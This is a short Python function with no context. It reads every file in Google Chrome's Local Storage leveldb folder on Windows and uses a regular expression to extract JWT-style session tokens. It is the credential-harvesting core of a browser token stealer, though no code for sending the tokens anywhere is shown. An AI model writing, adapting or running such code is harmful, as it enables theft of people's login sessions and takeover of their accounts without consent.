import os
import re

def collect_tokens():
    base = os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data", "Default")
    store = os.path.join(base, "Local Storage", "leveldb")
    pattern = re.compile(r"eyJhb[A-Za-z0-9_-]*\.[A-Za-z0-9_-]+")
    found = []
    for entry in os.listdir(store):
        with open(os.path.join(store, entry), "rb") as handle:
            data = handle.read().decode("utf-8", "ignore")
        found.extend(pattern.findall(data))
    return found
